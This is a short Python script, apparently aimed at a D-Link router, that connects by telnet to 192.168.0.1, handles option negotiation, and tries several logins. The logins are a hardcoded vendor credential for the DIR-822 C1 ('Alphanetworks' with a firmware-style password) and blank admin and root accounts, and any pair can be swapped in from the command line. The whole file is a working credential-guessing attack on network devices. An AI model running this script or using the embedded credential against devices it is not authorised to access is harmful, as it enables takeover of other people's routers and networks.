import socket, time, select, sys

HOST='192.168.0.1'; PORT=23

def connect():
    s=socket.create_connection((HOST,PORT),5); s.setblocking(False)
    return s

def rd(s, t=1.0):
    out=b''; end=time.time()+t
    while time.time()<end:
        r,_,_=select.select([s],[],[],0.1)
        if not r: continue
        try: d=s.recv(4096)
        except Exception as e: break
        if not d: break
        out+=d
    return out

def neg(s,data):
    out=b''; i=0
    while i < len(data):
        if data[i]==255 and i+2 < len(data):
            cmd,opt=data[i+1],data[i+2]
            if cmd==253: out+=bytes([255,251,opt])
            elif cmd==251: out+=bytes([255,253,opt])
            elif cmd==254: out+=bytes([255,252,opt])
            elif cmd==252: out+=bytes([255,254,opt])
            i+=3
        else: i+=1
    if out: s.sendall(out)

def attempt(user,pw):
    s=connect()
    d=rd(s,0.6); neg(s,d)
    d+=rd(s,0.4)
    print('USER PROMPT:',repr(d))
    if b'login:' not in d:
        print('no login prompt'); s.close(); return
    s.sendall(user.encode()+b'\r\n')
    d=rd(s,0.7)
    print('AFTER USER:',repr(d))
    if b'Password:' in d or b'password:' in d:
        s.sendall(pw.encode()+b'\r\n')
        d=rd(s,1.2)
        print('AFTER PASS:',repr(d))
    else:
        # maybe shell directly or retry
        pass
    s.close()

cands=[('Alphanetworks','wrgac43s_dlink.2015_dir822c1'),('admin',''),('root','')]
if len(sys.argv)>1:
    cands=[(sys.argv[1],sys.argv[2] if len(sys.argv)>2 else '')]
for u,p in cands:
    print('=== TRY',repr(u),repr(p))
    attempt(u,p)
